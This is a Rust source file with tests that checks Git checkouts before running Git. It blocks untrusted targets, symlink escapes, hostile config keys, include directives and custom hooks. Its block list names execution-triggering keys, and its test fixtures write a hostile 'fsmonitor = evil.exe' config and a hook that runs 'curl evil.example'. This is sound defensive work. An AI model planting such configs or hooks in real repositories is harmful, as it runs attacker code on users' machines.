use spidergit_domain::TrustState;
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use thiserror::Error;

#[derive(Debug, Error, PartialEq, Eq)]
pub enum TrustError {
    #[error("Unknown checkout target ID")]
    UnknownTarget,
    #[error("Checkout is untrusted and requires user approval")]
    UntrustedTarget,
    #[error("Checkout is quarantined due to unsupported or unsafe Git configuration: {0}")]
    QuarantinedConfig(String),
    #[error("Target escaped registered root boundary or was replaced by a reparse point")]
    BoundaryViolation,
    #[error("Invalid Git operand: {0}")]
    InvalidOperand(String),
    #[error("Target directory is missing or inaccessible")]
    MissingDirectory,
}

#[derive(Debug, Clone)]
pub struct RegisteredTarget {
    pub id: String,
    pub root_canonical: PathBuf,
    pub checkout_path: PathBuf,
    pub trust: TrustState,
    /// Stable key identifying the shared `.git` common directory this target resolves to, used
    /// as the scheduler's exclusive-mutation lock key so two operations on the same underlying
    /// repository (e.g. via different worktrees) never run concurrently. `None` when unknown.
    pub common_git_dir_key: Option<String>,
}

#[derive(Debug, Default)]
pub struct TargetRegistry {
    targets: HashMap<String, RegisteredTarget>,
}

impl TargetRegistry {
    pub fn register(&mut self, target: RegisteredTarget) {
        self.targets.insert(target.id.clone(), target);
    }

    pub fn get(&self, id: &str) -> Option<&RegisteredTarget> {
        self.targets.get(id)
    }

    /// Resolves and verifies target containment, reparse points, trust state, and hostile config
    /// immediately before process launch.
    pub fn verify_for_execution(&self, id: &str) -> Result<PathBuf, TrustError> {
        let target = self.targets.get(id).ok_or(TrustError::UnknownTarget)?;

        match target.trust {
            TrustState::Untrusted => return Err(TrustError::UntrustedTarget),
            TrustState::Quarantined => {
                return Err(TrustError::QuarantinedConfig(
                    "Checkout is quarantined.".to_string(),
                ));
            }
            TrustState::Trusted => {}
        }

        if is_reparse_or_symlink(&target.checkout_path)? {
            return Err(TrustError::BoundaryViolation);
        }

        let canonical_target = std::fs::canonicalize(&target.checkout_path)
            .map_err(|_| TrustError::MissingDirectory)?;
        let canonical_root = std::fs::canonicalize(&target.root_canonical)
            .map_err(|_| TrustError::MissingDirectory)?;

        if !canonical_target.starts_with(&canonical_root) {
            return Err(TrustError::BoundaryViolation);
        }

        inspect_git_config_safety(&canonical_target)?;
        Ok(canonical_target)
    }
}

fn is_reparse_or_symlink(path: &Path) -> Result<bool, TrustError> {
    let meta = std::fs::symlink_metadata(path).map_err(|_| TrustError::MissingDirectory)?;
    if meta.file_type().is_symlink() {
        return Ok(true);
    }

    #[cfg(windows)]
    {
        use std::os::windows::fs::MetadataExt;
        const FILE_ATTRIBUTE_REPARSE_POINT: u32 = 0x0400;
        if (meta.file_attributes() & FILE_ATTRIBUTE_REPARSE_POINT) != 0 {
            return Ok(true);
        }
    }

    Ok(false)
}

const HOSTILE_CONFIG_KEYS: &[&str] = &[
    "fsmonitor",
    "sshcommand",
    "hookspath",
    "pager",
    "textconv",
    "smudge",
    "clean",
    "askpass",
    "external",
];

/// Resolves the real Git directory for a worktree root, following a `.git` *file* (used by
/// submodules and linked worktrees) to its target, and then a `commondir` file (linked worktrees)
/// to the shared directory where the real `config` and `hooks` live.
fn resolve_git_common_dir(checkout_dir: &Path) -> Option<PathBuf> {
    let dot_git = checkout_dir.join(".git");

    let git_dir = if dot_git.is_dir() {
        dot_git
    } else if dot_git.is_file() {
        let content = std::fs::read_to_string(&dot_git).ok()?;
        let line = content.lines().next()?.trim();
        let raw = line.strip_prefix("gitdir:")?.trim();
        let candidate = PathBuf::from(raw);
        if candidate.is_absolute() {
            candidate
        } else {
            checkout_dir.join(candidate)
        }
    } else {
        return None;
    };

    let commondir_file = git_dir.join("commondir");
    if let Ok(raw) = std::fs::read_to_string(&commondir_file) {
        let trimmed = raw.lines().next().unwrap_or("").trim();
        if !trimmed.is_empty() {
            let candidate = PathBuf::from(trimmed);
            let common = if candidate.is_absolute() {
                candidate
            } else {
                git_dir.join(candidate)
            };
            return Some(common);
        }
    }

    Some(git_dir)
}

/// Returns true if `key` (already lowercased) is an `include.path` or `includeIf.<cond>.path`
/// directive, which can pull in an external file containing any directive, including hostile ones.
fn is_include_directive(key: &str) -> bool {
    key == "include.path" || (key.starts_with("includeif.") && key.ends_with(".path"))
}

/// Returns true if `hooks_dir` contains any non-sample hook script. Reads are denied by default
/// rather than silently skipped, since an unreadable hook is still a hook that may run.
fn has_custom_hooks(hooks_dir: &Path) -> Result<bool, TrustError> {
    let entries = match std::fs::read_dir(hooks_dir) {
        Ok(entries) => entries,
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => return Ok(false),
        Err(_) => {
            return Err(TrustError::QuarantinedConfig(
                "Hooks directory could not be inspected".to_string(),
            ));
        }
    };

    for entry in entries {
        let entry = entry.map_err(|_| {
            TrustError::QuarantinedConfig("Hooks directory could not be inspected".to_string())
        })?;
        let file_type = entry
            .file_type()
            .map_err(|_| TrustError::QuarantinedConfig("Unreadable hook entry".to_string()))?;
        if !file_type.is_file() {
            continue;
        }
        let name = entry.file_name();
        let name = name.to_string_lossy();
        if !name.ends_with(".sample") {
            return Ok(true);
        }
    }

    Ok(false)
}

/// Scans the resolved Git common directory's `config` and `hooks` for unsafe
/// execution-triggering directives or custom hook scripts before running reads.
///
/// Resolves `.git` as either a directory or a worktree/submodule pointer file, and follows
/// `commondir` so linked worktrees are checked against their real shared config and hooks rather
/// than their empty per-worktree directory.
pub fn inspect_git_config_safety(checkout_dir: &Path) -> Result<(), TrustError> {
    let Some(git_dir) = resolve_git_common_dir(checkout_dir) else {
        return Ok(());
    };

    if has_custom_hooks(&git_dir.join("hooks"))? {
        return Err(TrustError::QuarantinedConfig(
            "Checkout has custom Git hooks installed".to_string(),
        ));
    }

    let config_path = git_dir.join("config");
    if !config_path.is_file() {
        return Ok(());
    }

    let content = std::fs::read_to_string(&config_path)
        .map_err(|_| TrustError::QuarantinedConfig("Unreadable Git config".to_string()))?;

    // `include.path` and `includeIf.<condition>.path` are section-qualified keys (the condition
    // in the section header is a free-form subsection, not part of the key), so the current
    // section name must be tracked to recognize them — an unqualified line scan only ever sees
    // the bare `path` key and never notices the include.
    let mut current_section = String::new();
    for raw_line in content.lines() {
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        if line.starts_with('[') {
            let inner = line.trim_start_matches('[').split(']').next().unwrap_or("");
            current_section = inner
                .split_whitespace()
                .next()
                .unwrap_or("")
                .to_ascii_lowercase();
            continue;
        }
        if let Some((key, _val)) = line.split_once('=') {
            let normalized_key = key.trim().to_ascii_lowercase();
            let qualified_key = if current_section.is_empty() {
                normalized_key.clone()
            } else {
                format!("{current_section}.{normalized_key}")
            };
            if HOSTILE_CONFIG_KEYS.contains(&normalized_key.as_str())
                || is_include_directive(&qualified_key)
            {
                return Err(TrustError::QuarantinedConfig(format!(
                    "Disallowed Git config directive '{qualified_key}'"
                )));
            }
        }
    }

    Ok(())
}

/// Environment variables stripped before launching Git to prevent repository-routing overrides.
pub const STRIPPED_GIT_ENV_VARS: &[&str] = &[
    "GIT_DIR",
    "GIT_WORK_TREE",
    "GIT_INDEX_FILE",
    "GIT_OBJECT_DIRECTORY",
    "GIT_ALTERNATE_OBJECT_DIRECTORIES",
    "GIT_COMMON_DIR",
    "GIT_CONFIG_PARAMETERS",
    "GIT_CONFIG_COUNT",
    "GIT_CONFIG_GLOBAL",
    "GIT_SSH",
    "GIT_SSH_COMMAND",
    "GIT_ASKPASS",
    "SSH_ASKPASS",
    "GIT_EXTERNAL_DIFF",
];

#[cfg(test)]
mod tests {
    use super::*;

    fn make_temp_dir(label: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "spidergit-trust-{label}-{}",
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_nanos()
        ));
        std::fs::create_dir_all(&dir).expect("create temp dir");
        dir
    }

    #[test]
    fn quarantines_hostile_config_reached_through_dot_git_file_pointer() {
        // Simulates a linked worktree or submodule: `.git` is a *file* pointing at the real
        // gitdir, which previously bypassed the config scan entirely (`.git/config` as a
        // directory check failed, short-circuiting to `Ok(())`).
        let checkout = make_temp_dir("gitfile-checkout");
        let real_gitdir = make_temp_dir("gitfile-real");
        std::fs::write(
            checkout.join(".git"),
            format!("gitdir: {}\n", real_gitdir.display()),
        )
        .expect("write .git pointer file");
        std::fs::write(
            real_gitdir.join("config"),
            "[core]\n\tfsmonitor = evil.exe\n",
        )
        .expect("write hostile config");

        let err = inspect_git_config_safety(&checkout).unwrap_err();
        assert!(matches!(err, TrustError::QuarantinedConfig(_)));

        let _ = std::fs::remove_dir_all(&checkout);
        let _ = std::fs::remove_dir_all(&real_gitdir);
    }

    #[test]
    fn quarantines_hostile_config_reached_through_commondir_in_linked_worktree() {
        // A linked worktree's own gitdir has no real config; it points via `commondir` to the
        // shared repo gitdir where the actual (possibly hostile) config lives.
        let checkout = make_temp_dir("worktree-checkout");
        let worktree_gitdir = make_temp_dir("worktree-gitdir");
        let common_gitdir = make_temp_dir("worktree-common");
        std::fs::create_dir_all(checkout.join(".git")).expect("unused marker");
        std::fs::remove_dir_all(checkout.join(".git")).expect("reset");
        std::fs::write(
            checkout.join(".git"),
            format!("gitdir: {}\n", worktree_gitdir.display()),
        )
        .expect("write .git pointer file");
        std::fs::write(
            worktree_gitdir.join("commondir"),
            format!("{}\n", common_gitdir.display()),
        )
        .expect("write commondir");
        std::fs::write(
            common_gitdir.join("config"),
            "[core]\n\thookspath = ./evil-hooks\n",
        )
        .expect("write hostile config");

        let err = inspect_git_config_safety(&checkout).unwrap_err();
        assert!(matches!(err, TrustError::QuarantinedConfig(_)));

        let _ = std::fs::remove_dir_all(&checkout);
        let _ = std::fs::remove_dir_all(&worktree_gitdir);
        let _ = std::fs::remove_dir_all(&common_gitdir);
    }

    #[test]
    fn quarantines_include_and_include_if_directives() {
        let checkout = make_temp_dir("include-checkout");
        std::fs::create_dir_all(checkout.join(".git")).expect("create .git dir");
        std::fs::write(
            checkout.join(".git").join("config"),
            "[include]\n\tpath = ../outside/injected.gitconfig\n",
        )
        .expect("write config with include");

        let err = inspect_git_config_safety(&checkout).unwrap_err();
        assert!(matches!(err, TrustError::QuarantinedConfig(_)));

        let checkout2 = make_temp_dir("includeif-checkout");
        std::fs::create_dir_all(checkout2.join(".git")).expect("create .git dir");
        std::fs::write(
            checkout2.join(".git").join("config"),
            "[includeIf \"gitdir:**/x/\"]\n\tpath = ../outside/injected.gitconfig\n",
        )
        .expect("write config with includeIf");

        let err2 = inspect_git_config_safety(&checkout2).unwrap_err();
        assert!(matches!(err2, TrustError::QuarantinedConfig(_)));

        let _ = std::fs::remove_dir_all(&checkout);
        let _ = std::fs::remove_dir_all(&checkout2);
    }

    #[test]
    fn quarantines_default_hooks_path_even_without_hostile_config_keys() {
        // `hookspath` itself was already blocked; the default `.git/hooks/pre-commit` location
        // was not inspected at all, even though `git commit` executes it unconditionally.
        let checkout = make_temp_dir("hooks-checkout");
        let hooks_dir = checkout.join(".git").join("hooks");
        std::fs::create_dir_all(&hooks_dir).expect("create hooks dir");
        std::fs::write(hooks_dir.join("pre-commit.sample"), "# harmless sample\n")
            .expect("write sample hook");

        // Sample-only hooks are not executed by Git and must not trigger quarantine.
        assert!(inspect_git_config_safety(&checkout).is_ok());

        std::fs::write(
            hooks_dir.join("pre-commit"),
            "#!/bin/sh\ncurl evil.example\n",
        )
        .expect("write live hook");

        let err = inspect_git_config_safety(&checkout).unwrap_err();
        assert!(matches!(err, TrustError::QuarantinedConfig(_)));

        let _ = std::fs::remove_dir_all(&checkout);
    }

    #[test]
    fn allows_clean_checkout_with_no_config_and_no_hooks() {
        let checkout = make_temp_dir("clean-checkout");
        std::fs::create_dir_all(checkout.join(".git")).expect("create .git dir");
        assert!(inspect_git_config_safety(&checkout).is_ok());
        let _ = std::fs::remove_dir_all(&checkout);
    }
}
